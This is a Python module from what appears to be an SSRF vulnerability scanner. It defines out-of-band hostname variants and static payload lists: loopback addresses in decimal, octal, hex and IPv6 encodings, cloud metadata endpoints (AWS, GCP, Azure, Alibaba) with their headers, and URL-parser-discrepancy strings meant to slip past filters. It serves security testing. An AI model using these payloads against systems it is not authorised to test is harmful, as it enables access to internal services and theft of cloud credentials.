"""Predefined SSRF payload library — the gap found 2026-12-14 comparing
this tool against the 8 originally-reviewed tools properly (raw source,
not READMEs): confirm previously injected exactly ONE value per candidate
(a plain https:// canary URL, or one httpworkbench hostname). Real
scanners carry a library of VALUE forms, applied across positions — that's
what was actually missing, not position coverage (which this tool already
exceeds all 8 on: SPA crawling, GraphQL, multipart).

Two independent batteries, because they test two different things:

  oob_value_forms()      — variant FORMS of our OWN correlatable OOB
                            hostname (bare, scheme, port, userinfo, trailing
                            dot). Tests whether the sink's own URL-handling
                            code accepts a shape the "happy path" test
                            didn't. Every form still resolves to OUR
                            instance, so a hit is a real confirmed finding.

  internal_target_payloads() — STATIC values pointing at real
                            loopback/cloud-metadata targets, in encoded
                            forms meant to slip past a naive string-match
                            filter. These do NOT correlate via OOB (we
                            don't own 127.0.0.1 or 169.254.169.254) — a
                            "hit" here is a response-differential signal
                            only (see confirm/internal_probe.py), not a
                            confirmed finding on its own. Source for the
                            whole battery: PayloadsAllTheThings, "Server
                            Side Request Forgery" README (swisskyrepo),
                            sections "Bypassing Filters" and "Exploitation
                            via URL Scheme" — read from the raw file
                            2026-12-14, not from memory of the earlier
                            tool-comparison pass that missed it the first
                            time.
"""
from __future__ import annotations


def oob_value_forms(host: str) -> list[tuple[str, str]]:
    """(label, value) pairs — every value still resolves to `host`
    (an httpworkbench instance hostname, no scheme), so any hit on any
    of them is a real, confirmed finding. The label becomes the path on
    the shared instance, which is how a single poll disambiguates which
    form actually fired (see confirm/httpworkbench.py)."""
    return [
        ("bare_hostname", host),
        ("http_scheme", f"http://{host}/v/http_scheme"),
        ("https_scheme", f"https://{host}/v/https_scheme"),
        ("explicit_port_80", f"http://{host}:80/v/explicit_port_80"),
        ("trailing_dot", f"http://{host}./v/trailing_dot"),
        ("userinfo_prefix", f"http://x@{host}/v/userinfo_prefix"),
    ]


# (label, value, extra_headers) — value is the literal string to inject;
# extra_headers are set on OUR OWN probe request, not something we can
# force onto the target's outbound fetch. They exist only to catch one
# narrow, real bug class: an app that happens to forward some of the
# client's own request headers onto its server-side fetch (a proxy/
# passthrough bug). This does NOT bypass GCP/Azure's real requirement
# that THEIR request carry the header, or AWS IMDSv2's two-step token
# handshake -- neither is achievable via a single injected URL at all,
# documented in hunt-ssrf/SKILL.md. Added 2026-12-14 after the realization
# that the single prior "aws_gcp_azure_metadata" entry used AWS/Alibaba's
# path shape (/latest/meta-data/) for all three providers, which is
# simply the wrong path for GCP (/computeMetadata/v1/) and Azure
# (/metadata/instance) -- those two now get their own, correctly-pathed
# entries instead of silently reusing AWS's.
INTERNAL_TARGET_PAYLOADS: list[tuple[str, str, dict[str, str]]] = [
    ("localhost", "http://localhost/", {}),
    ("loopback_ip", "http://127.0.0.1/", {}),
    ("unspecified_ip", "http://0.0.0.0/", {}),
    ("short_loopback", "http://127.1/", {}),
    ("cidr_loopback_variant", "http://127.0.1.3/", {}),
    ("decimal_loopback", "http://2130706433/", {}),
    ("octal_loopback", "http://0177.0.0.1/", {}),
    ("hex_loopback", "http://0x7f000001/", {}),
    ("ipv6_loopback", "http://[::1]/", {}),
    ("ipv6_v4mapped_loopback", "http://[::ffff:127.0.0.1]/", {}),
    ("ip6_localhost_hostname", "http://ip6-localhost/", {}),
    ("aws_imds_v1", "http://169.254.169.254/latest/meta-data/", {}),
    ("gcp_metadata", "http://169.254.169.254/computeMetadata/v1/", {"Metadata-Flavor": "Google"}),
    ("azure_metadata", "http://169.254.169.254/metadata/instance?api-version=2021-02-01", {"Metadata": "true"}),
    ("decimal_metadata", "http://2852039166/", {}),
    ("hex_metadata", "http://0xa9fea9fe/", {}),
    ("alibaba_metadata", "http://100.100.100.200/latest/meta-data/", {}),
    ("nip_io_metadata", "http://169.254.169.254.nip.io/latest/meta-data/", {}),
    ("localtest_me", "http://localtest.me/", {}),
    ("dotlocalhost_tld", "http://ssrf-recon-probe.localhost/", {}),
]

# The URL-parsing-discrepancy battery (Orange Tsai, Black Hat 2017) needs
# a second, attacker-controlled-looking authority segment to demonstrate a
# parser disagreement — kept separate since it's a different shape of test
# (always paired against the SAME internal target, varying only how the
# authority component is split) rather than a flat value list.
URL_PARSER_DISCREPANCY_PAYLOADS: list[tuple[str, str]] = [
    ("backslash_at", "http://127.1.1.1:80\\@127.2.2.2:80/"),
    ("double_at", "http://127.1.1.1:80\\@@127.2.2.2:80/"),
    ("colon_double_at", "http://127.1.1.1:80:\\@@127.2.2.2:80/"),
    ("hash_at", "http://127.1.1.1:80#\\@127.2.2.2:80/"),
    ("missing_slashes", "http:127.0.0.1/"),
]
